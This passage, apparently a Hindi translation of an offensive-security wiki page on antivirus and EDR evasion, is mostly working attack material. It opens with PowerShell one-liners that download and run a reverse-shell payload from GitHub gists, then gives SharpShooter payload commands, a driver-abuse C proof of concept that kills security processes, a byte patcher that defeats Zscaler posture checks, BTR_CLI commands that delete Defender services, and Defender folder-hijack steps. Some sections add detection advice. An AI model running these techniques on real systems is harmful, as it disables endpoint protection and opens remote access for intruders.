powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/812060a13e57c815abe21ef04857b066/raw/81cd8d4b15925735ea32dff1ce5967ec42618edc/REV.txt', '.\REV.txt') }" && powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639/raw/4137019e70ab93c1f993ce16ecc7d7d07aa2463f/Rev.Shell', '.\Rev.Shell') }" && C:\Windows\Microsoft.Net\Framework64\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt Rev.Shell

32bit:
powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/812060a13e57c815abe21ef04857b066/raw/81cd8d4b15925735ea32dff1ce5967ec42618edc/REV.txt', '.\REV.txt') }" && powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639/raw/4137019e70ab93c1f993ce16ecc7d7d07aa2463f/Rev.Shell', '.\Rev.Shell') }" && C:\Windows\Microsoft.Net\Framework\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt Rev.Shell
```


{{#ref}}
https://gist.github.com/BankSecurity/469ac5f9944ed1b8c39129dc0037bb8f
{{#endref}}

C# ऑब्फ़स्केटर की सूची: [https://github.com/NotPrab/.NET-Obfuscator](https://github.com/NotPrab/.NET-Obfuscator)

### C++

```
sudo apt-get install mingw-w64

i686-w64-mingw32-g++ prometheus.cpp -o prometheus.exe -lws2_32 -s -ffunction-sections -fdata-sections -Wno-write-strings -fno-exceptions -fmerge-all-constants -static-libstdc++ -static-libgcc
```

- [https://github.com/paranoidninja/ScriptDotSh-MalwareDevelopment/blob/master/prometheus.cpp](https://github.com/paranoidninja/ScriptDotSh-MalwareDevelopment/blob/master/prometheus.cpp)
- [https://astr0baby.wordpress.com/2013/10/17/customizing-custom-meterpreter-loader/](https://astr0baby.wordpress.com/2013/10/17/customizing-custom-meterpreter-loader/)
- [https://www.blackhat.com/docs/us-16/materials/us-16-Mittal-AMSI-How-Windows-10-Plans-To-Stop-Script-Based-Attacks-And-How-Well-It-Does-It.pdf](https://www.blackhat.com/docs/us-16/materials/us-16-Mittal-AMSI-How-Windows-10-Plans-To-Stop-Script-Based-Attacks-And-How-Well-It-Does-It.pdf)
- [https://github.com/l0ss/Grouper2](https://github.com/l0ss/Grouper2)
- [http://www.labofapenetrationtester.com/2016/05/practical-use-of-javascript-and-com-for-pentesting.html](http://www.labofapenetrationtester.com/2016/05/practical-use-of-javascript-and-com-for-pentesting.html)
- [http://niiconsulting.com/checkmate/2018/06/bypassing-detection-for-a-reverse-meterpreter-shell/](http://niiconsulting.com/checkmate/2018/06/bypassing-detection-for-a-reverse-meterpreter-shell/)

### <span class="translation-source-anchor" id="using-python-for-build-injectors-example"></span>बिल्ड इंजेक्टर के उदाहरण के लिए Python का उपयोग:

- [https://github.com/cocomelonc/peekaboo](https://github.com/cocomelonc/peekaboo)

### <span class="translation-source-anchor" id="other-tools"></span>अन्य टूल

```bash
# Veil Framework:
https://github.com/Veil-Framework/Veil

# Shellter
https://www.shellterproject.com/download/

# Sharpshooter
# https://github.com/mdsecactivebreach/SharpShooter
# Javascript Payload Stageless:
SharpShooter.py --stageless --dotnetver 4 --payload js --output foo --rawscfile ./raw.txt --sandbox 1=contoso,2,3

# Stageless HTA Payload:
SharpShooter.py --stageless --dotnetver 2 --payload hta --output foo --rawscfile ./raw.txt --sandbox 4 --smuggle --template mcafee

# Staged VBS:
SharpShooter.py --payload vbs --delivery both --output foo --web http://www.foo.bar/shellcode.payload --dns bar.foo --shellcode --scfile ./csharpsc.txt --sandbox 1=contoso --smuggle --template mcafee --dotnetver 4

# Donut:
https://github.com/TheWover/donut

# Vulcan
https://github.com/praetorian-code/vulcan
```

### <span class="translation-source-anchor" id="more"></span>और जानकारी

- [https://github.com/Seabreg/Xeexe-TopAntivirusEvasion](https://github.com/Seabreg/Xeexe-TopAntivirusEvasion)

## <span class="translation-source-anchor" id="bring-your-own-vulnerable-driver-byovd--killing-avedr-from-kernel-space"></span>अपना असुरक्षित ड्राइवर लाएँ (BYOVD) – कर्नेल स्पेस से AV/EDR को समाप्त करना

Storm-2603 ने रैंसमवेयर डालने से पहले एंडपॉइंट सुरक्षा को निष्क्रिय करने के लिए **Antivirus Terminator** नामक एक छोटी कंसोल उपयोगिता का इस्तेमाल किया। यह टूल अपना **कमज़ोर, लेकिन हस्ताक्षरित ड्राइवर** साथ लाता है और उसका दुरुपयोग करके विशेषाधिकार-प्राप्त कर्नेल कार्रवाइयाँ करता है, जिन्हें Protected-Process-Light (PPL) AV सेवाएँ भी रोक नहीं सकतीं।<sup>[[12]](#references)</sup>

मुख्य निष्कर्ष
1. **हस्ताक्षरित ड्राइवर**: डिस्क पर डिलीवर की गई फ़ाइल `ServiceMouse.sys` है, लेकिन बाइनरी Antiy Labs के “System In-Depth Analysis Toolkit” का वैध रूप से हस्ताक्षरित ड्राइवर `AToolsKrnl64.sys` है। ड्राइवर पर Microsoft का मान्य हस्ताक्षर होने के कारण, Driver-Signature-Enforcement (DSE) सक्षम होने पर भी यह लोड हो जाता है।
2. **सेवा इंस्टॉलेशन**:
   ```powershell
   sc create ServiceMouse type= kernel binPath= "C:\Windows\System32\drivers\ServiceMouse.sys"
   sc start  ServiceMouse
   ```
   पहली पंक्ति ड्राइवर को **कर्नेल सेवा** के रूप में पंजीकृत करती है और दूसरी उसे शुरू करती है, ताकि `\\.\ServiceMouse` यूज़र लैंड से उपलब्ध हो जाए।
3. **ड्राइवर द्वारा उपलब्ध कराए गए IOCTL**
   | IOCTL कोड | क्षमता                              |
   |-----------:|-----------------------------------------|
   | `0x99000050` | PID द्वारा किसी भी प्रक्रिया को समाप्त करें (Defender/EDR सेवाओं को मारने के लिए उपयोग किया जाता है) |
   | `0x990000D0` | डिस्क पर मौजूद किसी भी फ़ाइल को हटाएँ |
   | `0x990001D0` | ड्राइवर को अनलोड करें और सेवा हटाएँ |

   न्यूनतम C प्रूफ़-ऑफ़-कॉन्सेप्ट:
   ```c
   #include <windows.h>
   
   int main(int argc, char **argv){
       DWORD pid = strtoul(argv[1], NULL, 10);
       HANDLE hDrv = CreateFileA("\\\\.\\ServiceMouse", GENERIC_READ|GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
       DeviceIoControl(hDrv, 0x99000050, &pid, sizeof(pid), NULL, 0, NULL, NULL);
       CloseHandle(hDrv);
       return 0;
   }
   ```
4. **यह क्यों काम करता है**: BYOVD यूज़र-मोड सुरक्षा को पूरी तरह दरकिनार करता है; कर्नेल में चलने वाला कोड *सुरक्षित* प्रक्रियाओं को खोल सकता है, उन्हें समाप्त कर सकता है या PPL/PP, ELAM और अन्य सख्तीकरण सुविधाओं की परवाह किए बिना कर्नेल ऑब्जेक्ट्स के साथ छेड़छाड़ कर सकता है।

पता लगाना / शमन
• Microsoft की असुरक्षित-ड्राइवर ब्लॉक सूची सक्षम करें (`HVCI`, `Smart App Control`) ताकि Windows `AToolsKrnl64.sys` को लोड करने से इनकार कर दे।
• नई *कर्नेल* सेवाओं के बनने पर निगरानी रखें और चेतावनी दें कि कोई ड्राइवर विश्व-लेखन-योग्य डायरेक्टरी से लोड हो रहा है या अनुमति-सूची में मौजूद नहीं है।
•  कस्टम डिवाइस ऑब्जेक्ट्स के यूज़र-मोड हैंडल्स पर नज़र रखें, जिनके बाद संदिग्ध `DeviceIoControl` कॉल हों।

### <span class="translation-source-anchor" id="bypassing-zscaler-client-connector-posture-checks-via-on-disk-binary-patching"></span>डिस्क पर मौजूद बाइनरी को पैच करके Zscaler Client Connector के डिवाइस-पोस्चर चेक को दरकिनार करना

Zscaler का **Client Connector** डिवाइस-पोस्चर नियमों को स्थानीय रूप से लागू करता है और परिणामों को अन्य घटकों तक पहुँचाने के लिए Windows RPC पर निर्भर करता है। डिज़ाइन के दो कमजोर विकल्प पूर्ण बाईपास को संभव बनाते हैं:

1. पोश्चर का मूल्यांकन **पूरी तरह क्लाइंट-साइड** होता है (सर्वर को एक बूलियन भेजा जाता है)।
2. आंतरिक RPC एंडपॉइंट केवल यह सत्यापित करते हैं कि कनेक्ट करने वाला एक्ज़ीक्यूटेबल **Zscaler द्वारा हस्ताक्षरित** है (`WinVerifyTrust` के ज़रिए)।<sup>[[11]](#references)</sup>

**डिस्क पर मौजूद चार हस्ताक्षरित बाइनरी में पैच लगाकर** , दोनों तंत्रों को निष्क्रिय किया जा सकता है:

| बाइनरी | मूल लॉजिक में पैच लगाया गया | परिणाम |
|--------|------------------------|---------|
| `ZSATrayManager.exe` | `devicePostureCheck() → return 0/1` | हमेशा `1` लौटाता है, इसलिए हर जाँच अनुपालन में दिखाई देती है |
| `ZSAService.exe` | `WinVerifyTrust` को अप्रत्यक्ष कॉल | NOP किया गया ⇒ कोई भी प्रक्रिया (हस्ताक्षरित न होने वाली भी) RPC पाइप से जुड़ सकती है |
| `ZSATrayHelper.dll` | `verifyZSAServiceFileSignature()` | इसे `mov eax,1 ; ret` से बदला गया |
| `ZSATunnel.exe` | टनल पर अखंडता-जाँच | शॉर्ट-सर्किट किया गया |

पैचर का संक्षिप्त अंश:

```python
pattern = bytes.fromhex("44 89 AC 24 80 02 00 00")
replacement = bytes.fromhex("C6 84 24 80 02 00 00 01")  # force result = 1

with open("ZSATrayManager.exe", "r+b") as f:
    data = f.read()
    off = data.find(pattern)
    if off == -1:
        print("pattern not found")
    else:
        f.seek(off)
        f.write(replacement)
```

मूल फ़ाइलें बदलने और सर्विस स्टैक को फिर से शुरू करने के बाद:

* पोश्चर की **सभी** जाँचें **हरी/अनुपालन में** दिखाई देती हैं।
* बिना हस्ताक्षर वाली या संशोधित बाइनरी नामित-पाइप RPC एंडपॉइंट खोल सकती हैं (उदाहरण के लिए, `\\RPC Control\\ZSATrayManager_talk_to_me`)।
* समझौता किया गया होस्ट, Zscaler नीतियों द्वारा परिभाषित आंतरिक नेटवर्क तक अप्रतिबंधित पहुँच प्राप्त कर लेता है।

यह केस स्टडी दिखाती है कि केवल क्लाइंट-साइड पर किए गए भरोसे के फ़ैसलों और साधारण हस्ताक्षर-जाँचों को कुछ बाइट्स में पैच लगाकर कैसे हराया जा सकता है।

## <span class="translation-source-anchor" id="microsoft-defender-btrsys-trusted-functionality-abuse"></span>Microsoft Defender `BTR.sys` की विश्वसनीय कार्यक्षमता का दुरुपयोग

Defender का **बूट-टाइम रिमूवल** ड्राइवर, क्लासिक BYOVD का एक उपयोगी प्रतिउदाहरण है। `BTR.sys` Microsoft का एक वैध, हस्ताक्षरित उपचार घटक है, जिसमें मेमोरी करप्शन संबंधी कोई बग नहीं है और न ही कोई IOCTL इंटरफ़ेस है; एडमिनिस्ट्रेटर पहुँच और `SeLoadDriverPrivilege` प्राप्त करने के बाद, ऑपरेटर इसके बजाय इसके निजी उपचार लेनदेन को जाली बना सकता है और इच्छित Ring-0 फ़ाइल/रजिस्ट्री कार्रवाइयाँ कर सकता है। यह **सिस्टम से समझौता होने के बाद AV/EDR को निष्क्रिय करने का एक तरीका है, शुरुआती पहुँच या विशेषाधिकार बढ़ाने का नहीं**, और किसी स्पष्ट रूप से पहचाने जाने वाले तृतीय-पक्ष ड्राइवर को आयात करने के बजाय, ड्राइवर को लक्ष्य की अपनी `MpEngine.dll` के `BOOTTIMETOOL` संसाधन से निकाला जा सकता है।<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="staging-the-one-shot-driver"></span>एकबारगी इस्तेमाल वाले ड्राइवर को स्टेज करना

Defender आम तौर पर संसाधन को एक यादृच्छिक `[a-z]{8}.sys` फ़ाइल के रूप में छोड़ता है और इसी तरह नाम वाली कर्नेल सेवा पंजीकृत करता है। `DriverEntry` सेवा का `Args` मान पढ़ता है, संदर्भित NTFS ADS खोलता है, कार्रवाई सूची को डिक्रिप्ट और मान्य करता है, फ़ीडबैक लिखता है, और सफल निष्पादन के बाद `0xC0000056` (`STATUS_DELETE_PENDING`) लौटाता है, ताकि ड्राइवर रेज़िडेंट बने रहने के बजाय अनलोड हो जाए। जाली सेवा में निम्नलिखित विशिष्ट मान होते हैं।<sup>[[36]](#references)[[37]](#references)</sup>

```text
Type         = 1
Start        = 1
ErrorControl = 0
ImagePath    = \??\C:\Windows\System32\drivers\<random>.sys
Group        = Boot Bus Extender
Args         = C:\Windows\System32\drivers\<random>.sys:changelist
```

`:changelist` स्ट्रीम में एक RC4-एन्क्रिप्टेड ब्लॉब होता है। विश्लेषित बिल्ड एक निश्चित 256-बाइट कुंजी का पुनः उपयोग करते हैं, इसलिए एन्क्रिप्शन प्राधिकरण की सीमा नहीं है। एक मान्य प्लेनटेक्स्ट में 24-बाइट का वैश्विक हेडर (`Magic=0xFEE1DEAD`, `Version=2`, `PayloadOffset=0x10`, हेडर CRC और पेलोड से निकाली गई लेन-देन ID) होता है, जिसके बाद एक नल-टर्मिनेटेड UTF-16 फ़ीडबैक पथ और कितने भी आइटम होते हैं। हर आइटम में 16-बाइट का हेडर (`DataSize`, `Action`, `HeaderCRC`, `DataCRC`) और कार्रवाई-विशिष्ट डेटा होता है, जिसका अंत **ठीक चार NUL बाइट्स** से होता है। हर हेडर/डेटा क्षेत्र को CRC-32 बहुपद `0xEDB88320`, प्रारंभिक स्थिति `0xFFFFFFFF`, और **कोई फ़ाइनल XOR नहीं** (`~CRC32`) का उपयोग करके स्वतंत्र रूप से जाँचा जाता है; हर क्षेत्र के लिए CRC स्थिति रीसेट की जाती है।<sup>[[36]](#references)[[37]](#references)</sup>

स्वीकृत कार्रवाई ID ये कर्नेल प्रिमिटिव उपलब्ध कराती हैं।<sup>[[36]](#references)[[37]](#references)</sup>

| ID | आइटम डेटा | परिणाम |
| --- | --- | --- |
| 1 | `[UTF-16 path]` | किसी फ़ाइल को हटाएँ, लॉक की गई फ़ाइल सहित |
| 2 | `[UTF-16 path]` | खाली डायरेक्टरी हटाएँ |
| 3 | `[Flags][source][destination]` | फ़ाइल को हमलावर द्वारा चुने गए संरक्षित पथ पर ले जाएँ; खाली गंतव्य का अर्थ है हटाना |
| 4 | `[Flags][key path]` | रजिस्ट्री कुंजी को रिकर्सिव ढंग से हटाएँ |
| 5 | `[Flags][key path + "\\" + value]` | रजिस्ट्री मान हटाएँ |
| 6 | `[Flags][type][size][key path + "\\" + value][data]` | रजिस्ट्री मान बनाएँ/अपडेट करें और अनुपस्थित कुंजी पथ बनाएँ |

कार्रवाई 5 और 6 के लिए, वायर पर कुंजी/मान विभाजक **लगातार दो बैकस्लैश** हैं; पारंपरिक रूप से फ़ॉर्मैट किया गया पथ सही ढंग से विभाजित नहीं होगा। फ़ीडबैक फ़ाइल ज़्यादातर अनुरोध की प्रतिलिपि होती है, लेकिन हर आइटम के पहले चार डेटा बाइट उसके परिणामी `NTSTATUS` बन जाते हैं। कार्रवाई 1 और 2 के लिए, जिनमें शुरुआत में फ़्लैग फ़ील्ड नहीं होता, BTR स्थिति के लिए जगह बनाने हेतु पथ को चार आरक्षित अंतिम बाइटों में खिसका देता है।<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="btr_cli-workflow-and-early-boot-window"></span>`BTR_CLI` कार्यप्रवाह और शुरुआती-बूट अवधि

[`BTR_CLI`](https://github.com/Dump-GUY/BTR_CLI) पूरी प्रक्रिया लागू करता है: स्थानीय Defender से `BTR.sys` निकालना, `<random>.sys:changelist` और फ़ीडबैक स्ट्रीम बनाना, चेन की गई कार्रवाइयों को क्रमबद्ध/चेकसम/एन्क्रिप्ट करना, सेवा रजिस्ट्री कुंजी सीधे बनाना, फिर `NtLoadDriver` को `-trigger now` के लिए कॉल करना या उसे `-trigger boot` के लिए सिस्टम-स्टार्ट ड्राइवर के रूप में छोड़ देना। सीधे रजिस्ट्री में स्टेजिंग करने से सामान्य SCM `CreateServiceW` पथ बच जाता है और इसलिए सेवा-इंस्टॉलेशन Event ID 7045 **उत्पन्न नहीं** होता। बूट-ट्रिगर किए गए आर्टिफ़ैक्ट बाद में `BTR_CLI.exe -cleanup <service_name>`.<sup>[[36]](#references)[[37]](#references)</sup> से हटाए जा सकते हैं

```powershell
# Runtime: remove protected security-service registrations from Ring 0
BTR_CLI.exe -chain -item "4|HKLM\SYSTEM\CurrentControlSet\Services\WdFilter" -item "4|HKLM\SYSTEM\CurrentControlSet\Services\WinDefend" -trigger now

# Boot: delete a security driver before its user-mode protection stack starts
BTR_CLI.exe -a 1 -s "C:\Windows\System32\drivers\wd\WdFilter.sys" -trigger boot
```

`Start=0` उपयोग योग्य नहीं है, क्योंकि स्टोरेज स्टैक और `SystemRoot` लिंक तैयार होने से पहले BTR, `DriverEntry` से फ़ाइल I/O करता है। इसके बजाय `Start=1` और उच्च-प्राथमिकता वाला `Boot Bus Extender` समूह Phase 1 में चलता है: NTFS उपयोग योग्य है, लेकिन सिस्टम-स्टार्ट के कई सुरक्षा ड्राइवर और यूज़र-मोड EDR सेवाएँ अभी आरंभ नहीं हुई हैं। `WdFilter` जैसे बूट-स्टार्ट फ़िल्टर पहले से लोड हो सकते हैं, फिर भी BTR अगली शुरुआत से पहले उनकी बाइनरी या सेवा कॉन्फ़िगरेशन हटा सकता है और SCM द्वारा लॉन्च किए जाने से पहले सेवा निष्पादनयोग्य फ़ाइलें मिटा सकता है। ELAM इस कमी को दूर नहीं करता, क्योंकि BTR बूट-स्टार्ट मूल्यांकन के बाद चलता है और उसके पास एक मान्य Microsoft हस्ताक्षर होता है।<sup>[[36]](#references)</sup>

एक ही ट्रांज़ैक्शन में कई कार्रवाइयाँ निष्पादित होती हैं। PoC हार्ड-कोड किए गए `\SystemRoot\Temp\BootClean.log` के लिए Action 1 को सबसे पहले जोड़ता है: BTR यह लॉग बनाता है, फिर अपने ही डिलीट अनुरोध को पूरा करके अनलोड होने से पहले उसे हटा देता है। इससे सबूत कम हो जाते हैं, जबकि `<random>.sys:<random>.dat` में फ़ीडबैक रखने से ड्राइवर और दोनों स्ट्रीम एक साथ हटाए जा सकते हैं।<sup>[[36]](#references)[[37]](#references)</sup>

### <span class="translation-source-anchor" id="high-signal-detection-correlations"></span>उच्च-सिग्नल पहचान सहसंबंध

केवल हस्ताक्षर पर आधारित नियम और Microsoft की असुरक्षित-ड्राइवर ब्लॉकलिस्ट, BTR की इच्छित कार्यक्षमता के दुरुपयोग को संबोधित नहीं करते। इन व्यवहारगत सहसंबंधों को प्राथमिकता दें, और Defender की वैध वंशावली को किसी मनमाने लॉन्चर से अलग पहचानें।<sup>[[36]](#references)</sup>

- **Sysmon 15:** `.sys:changelist` का बनना BTR स्टेजिंग में सार्वभौमिक है। उसी `.sys` से जुड़ा `.dat` ADS विशेष रूप से संदिग्ध है, क्योंकि वैध Defender आम तौर पर फ़ीडबैक को `C:\ProgramData\Microsoft\Windows Defender\Scans\RebootActions\` के नीचे रखता है।
- **System 7045 के बिना Sysmon 12/13:** `HKLM\SYSTEM\CurrentControlSet\Services\<random>` का प्रत्यक्ष निर्माण, जिसमें `Args=...:changelist` और `Group=Boot Bus Extender` हों, उससे संबंधित करें जिसमें SCM का कोई मिलान करता इंस्टॉलेशन इवेंट न हो।
- **Sysmon 6 -> 23:** गैर-Defender वंशावली से ज्ञात BTR ड्राइवर लोड होने के बाद `System`/PID 4 के नाम से की गई फ़ाइल हटाने की कार्रवाई से सहसंबंध करें, विशेषकर सुरक्षा बाइनरी के लिए।
- **Sysmon 11 -> 23:** `System`/PID 4 द्वारा `\SystemRoot\Temp\BootClean.log` को तेज़ी से बनाने और हटाने पर अलर्ट दें।
- `SeLoadDriverPrivilege` के आवंटन/सक्रियण को सीमित करें और उसका ऑडिट करें; जब `cmd.exe`, PowerShell या कोई अज्ञात प्रक्रिया सुरक्षा-टूल ड्राइवर को स्टेज करे, तो केवल Microsoft हस्ताक्षर पर्याप्त भरोसा नहीं देता।

## <span class="translation-source-anchor" id="abusing-protected-process-light-ppl-to-tamper-avedr-with-lolbins"></span>LOLBINs से AV/EDR के साथ छेड़छाड़ करने के लिए Protected Process Light (PPL) का दुरुपयोग

Protected Process Light (PPL) हस्ताक्षरकर्ता/स्तर की पदानुक्रम लागू करता है, ताकि केवल समान या उच्चतर सुरक्षा वाले प्रोसेस ही एक-दूसरे के साथ छेड़छाड़ कर सकें। आक्रामक दृष्टिकोण से, यदि आप वैध रूप से PPL-सक्षम बाइनरी लॉन्च कर सकते हैं और उसके आर्ग्युमेंट नियंत्रित कर सकते हैं, तो आप सौम्य कार्यक्षमता (जैसे, लॉगिंग) को एक सीमित, AV/EDR द्वारा उपयोग की जाने वाली संरक्षित डायरेक्टरियों के विरुद्ध PPL-समर्थित लेखन प्रिमिटिव में बदल सकते हैं।<sup>[[16]](#references)[[17]](#references)[[18]](#references)[[19]](#references)[[20]](#references)</sup>

किसी प्रोसेस को PPL के रूप में चलाने के लिए क्या आवश्यक है
- लक्ष्य EXE (और लोड की गई सभी DLL) पर PPL-सक्षम EKU के साथ हस्ताक्षर होना चाहिए।
- प्रोसेस को इन फ़्लैग्स के साथ CreateProcess का उपयोग करके बनाया जाना चाहिए: `EXTENDED_STARTUPINFO_PRESENT | CREATE_PROTECTED_PROCESS`.
- बाइनरी के हस्ताक्षरकर्ता से मेल खाने वाला संगत सुरक्षा स्तर अनुरोधित होना चाहिए (जैसे, एंटी-मैलवेयर हस्ताक्षरकर्ताओं के लिए `PROTECTION_LEVEL_ANTIMALWARE_LIGHT`, Windows हस्ताक्षरकर्ताओं के लिए `PROTECTION_LEVEL_WINDOWS`)। गलत स्तर होने पर प्रोसेस बनाना विफल होगा।

PP/PPL और LSASS सुरक्षा का व्यापक परिचय यहाँ भी देखें:

{{#ref}}
stealing-credentials/credentials-protections.md
{{#endref}}

लॉन्चर टूलिंग
- ओपन-सोर्स सहायक: CreateProcessAsPPL (सुरक्षा स्तर चुनता है और लक्ष्य EXE को आर्ग्युमेंट आगे भेजता है):
  - [https://github.com/2x7EQ13/CreateProcessAsPPL](https://github.com/2x7EQ13/CreateProcessAsPPL)<sup>[[19]](#references)</sup>
- उपयोग का तरीका:

```text
CreateProcessAsPPL.exe <level 0..4> <path-to-ppl-capable-exe> [args...]
# example: spawn a Windows-signed component at PPL level 1 (Windows)
CreateProcessAsPPL.exe 1 C:\Windows\System32\ClipUp.exe <args>
# example: spawn an anti-malware signed component at level 3
CreateProcessAsPPL.exe 3 <anti-malware-signed-exe> <args>
```

LOLBIN प्रिमिटिव: ClipUp.exe
- हस्ताक्षरित सिस्टम बाइनरी `C:\Windows\System32\ClipUp.exe` स्वयं को लॉन्च करती है और कॉलर द्वारा निर्दिष्ट पथ पर लॉग फ़ाइल लिखने के लिए एक पैरामीटर स्वीकार करती है।
- PPL प्रक्रिया के रूप में लॉन्च होने पर, फ़ाइल लेखन PPL के समर्थन से होता है।
- ClipUp रिक्त स्थान वाले पथों को पार्स नहीं कर सकता; आम तौर पर सुरक्षित स्थानों तक पहुँचने के लिए 8.3 छोटे पथों का उपयोग करें।

8.3 छोटे पथों के सहायक
- छोटे नामों की सूची बनाएँ: प्रत्येक पैरेंट डायरेक्टरी में `dir /x`।
- cmd में छोटा पथ निकालें: `for %A in ("C:\ProgramData\Microsoft\Windows Defender\Platform") do @echo %~sA`

दुरुपयोग की कड़ी (सारांश)
1) लॉन्चर (जैसे, CreateProcessAsPPL) का उपयोग करके PPL-सक्षम LOLBIN (ClipUp) को `CREATE_PROTECTED_PROCESS` के साथ लॉन्च करें।
2) ClipUp को लॉग-पथ आर्ग्युमेंट दें, ताकि किसी सुरक्षित AV डायरेक्टरी (जैसे, Defender Platform) में फ़ाइल बनाई जा सके। ज़रूरत पड़ने पर 8.3 छोटे नामों का उपयोग करें।
3) यदि लक्ष्य बाइनरी चलते समय AV द्वारा सामान्यतः खुली/लॉक रहती है (जैसे, MsMpEng.exe), तो एक ऑटो-स्टार्ट सेवा इंस्टॉल करके लेखन को बूट के समय, AV के शुरू होने से पहले निर्धारित करें, जो भरोसेमंद ढंग से पहले चलती हो। Process Monitor (बूट लॉगिंग) से बूट क्रम की पुष्टि करें।
4) रीबूट पर, PPL-समर्थित लेखन AV द्वारा अपनी बाइनरी लॉक करने से पहले होता है, जिससे लक्ष्य फ़ाइल दूषित हो जाती है और स्टार्टअप रुक जाता है।

उदाहरण इनवोकेशन (सुरक्षा के लिए पथों को छिपाया/छोटा किया गया है):

```text
# Run ClipUp as PPL at Windows signer level (1) and point its log to a protected folder using 8.3 names
CreateProcessAsPPL.exe 1 C:\Windows\System32\ClipUp.exe -ppl C:\PROGRA~3\MICROS~1\WINDOW~1\Platform\<ver>\samplew.dll
```

टिप्पणियाँ और सीमाएँ
- आप यह नियंत्रित नहीं कर सकते कि ClipUp क्या लिखता है—सिर्फ़ उसका स्थान तय कर सकते हैं; यह तरीका सटीक सामग्री डालने के बजाय फ़ाइल को दूषित करने के लिए उपयुक्त है।
- सेवा इंस्टॉल/शुरू करने के लिए स्थानीय एडमिन/SYSTEM अधिकार और रीबूट का अवसर आवश्यक है।
- समय बहुत महत्वपूर्ण है: लक्ष्य फ़ाइल खुली नहीं होनी चाहिए; बूट-समय निष्पादन फ़ाइल लॉक से बचाता है।

पहचान
- बूट के आसपास असामान्य आर्ग्युमेंट के साथ `ClipUp.exe` की प्रक्रिया बनना, खासकर जब पैरेंट गैर-मानक लॉन्चर हों।
- ऐसी नई सेवाएँ जो संदिग्ध बाइनरी को ऑटो-स्टार्ट के लिए कॉन्फ़िगर करती हैं और लगातार Defender/AV से पहले शुरू होती हैं। Defender स्टार्टअप विफलताओं से पहले सेवा बनाने/बदलने की जाँच करें।
- Defender बाइनरी/Platform डायरेक्टरी पर फ़ाइल अखंडता निगरानी रखें; सुरक्षित-प्रक्रिया फ़्लैग वाले प्रोसेस द्वारा अप्रत्याशित फ़ाइल निर्माण/संशोधन पर ध्यान दें।
- ETW/EDR टेलीमेट्री: `CREATE_PROTECTED_PROCESS` के साथ बनाई गई प्रक्रियाओं और गैर-AV बाइनरी द्वारा PPL स्तर के असामान्य उपयोग पर नज़र रखें।

निवारण
- WDAC/Code Integrity: सीमित करें कि कौन-सी हस्ताक्षरित बाइनरी PPL के रूप में चल सकती हैं और किन पैरेंट प्रक्रियाओं के अंतर्गत; वैध संदर्भों के बाहर ClipUp के निष्पादन को रोकें।
- सेवा स्वच्छता: ऑटो-स्टार्ट सेवाओं के निर्माण/संशोधन को सीमित करें और स्टार्ट-ऑर्डर में हेरफेर की निगरानी करें।
- सुनिश्चित करें कि Defender की छेड़छाड़-सुरक्षा और अर्ली-लॉन्च सुरक्षा सक्षम हों; बाइनरी के दूषित होने का संकेत देने वाली स्टार्टअप त्रुटियों की जाँच करें।
- यदि आपके परिवेश के अनुकूल हो, तो सुरक्षा टूलिंग वाले वॉल्यूम पर 8.3 शॉर्ट-नेम जनरेशन बंद करने पर विचार करें (अच्छी तरह परीक्षण करें)।

## <span class="translation-source-anchor" id="tampering-microsoft-defender-via-platform-version-folder-symlink-hijack"></span>प्लैटफ़ॉर्म वर्ज़न फ़ोल्डर सिमलिंक हाइजैक के ज़रिए Microsoft Defender से छेड़छाड़

Windows Defender यह चुनता है कि वह नीचे दिए गए स्थान के सबफ़ोल्डरों की गणना करके किस प्लैटफ़ॉर्म से चलेगा:
- `C:\ProgramData\Microsoft\Windows Defender\Platform\`

यह सबसे ऊँची लेक्सिकोग्राफ़िक वर्ज़न स्ट्रिंग वाला सबफ़ोल्डर चुनता है (जैसे, `4.18.25070.5-0`), फिर वहीं से Defender की सेवा प्रक्रियाएँ शुरू करता है (सेवा/रजिस्ट्री पथ उसी के अनुसार अपडेट करता है)। इस चयन में डायरेक्टरी रीपार्स पॉइंट (सिमलिंक) समेत डायरेक्टरी प्रविष्टियों पर भरोसा किया जाता है। एक प्रशासक इसका लाभ उठाकर Defender को हमलावर के लिखने योग्य पथ पर रीडायरेक्ट कर सकता है और DLL साइडलोडिंग या सेवा में व्यवधान पैदा कर सकता है।<sup>[[21]](#references)[[22]](#references)</sup>

पूर्वापेक्षाएँ
- स्थानीय प्रशासक (Platform फ़ोल्डर में डायरेक्टरी/सिमलिंक बनाने के लिए आवश्यक)
- रीबूट करने या Defender को प्लैटफ़ॉर्म का फिर से चयन करवाने की क्षमता (बूट पर सेवा पुनः प्रारंभ)
- केवल अंतर्निहित टूल आवश्यक (mklink)

यह क्यों काम करता है
- Defender अपने फ़ोल्डरों में लिखने से रोकता है, लेकिन उसका प्लैटफ़ॉर्म चयन डायरेक्टरी प्रविष्टियों पर भरोसा करता है और यह सत्यापित किए बिना कि लक्ष्य किसी संरक्षित/विश्वसनीय पथ पर जाता है, लेक्सिकोग्राफ़िक रूप से सबसे ऊँचा वर्ज़न चुनता है।

चरण-दर-चरण (उदाहरण)
1) मौजूदा प्लैटफ़ॉर्म फ़ोल्डर की लिखने योग्य प्रतिलिपि तैयार करें, जैसे `C:\TMP\AV`:
```cmd
set SRC="C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.25070.5-0"
set DST="C:\TMP\AV"
robocopy %SRC% %DST% /MIR
```
2) अपने फ़ोल्डर की ओर इशारा करने वाला, अधिक वर्ज़न वाला डायरेक्टरी सिमलिंक Platform के भीतर बनाएँ:
```cmd
mklink /D "C:\ProgramData\Microsoft\Windows Defender\Platform\5.18.25070.5-0" "C:\TMP\AV"
```
3) चयन शुरू करें (रीबूट करने की सलाह दी जाती है):
```cmd
shutdown /r /t 0
```
4) पुष्टि करें कि MsMpEng.exe (WinDefend) रीडायरेक्ट किए गए पथ से चल रहा है:
```powershell
Get-Process MsMpEng | Select-Object Id,Path
# or
wmic process where name='MsMpEng.exe' get ProcessId,ExecutablePath
```
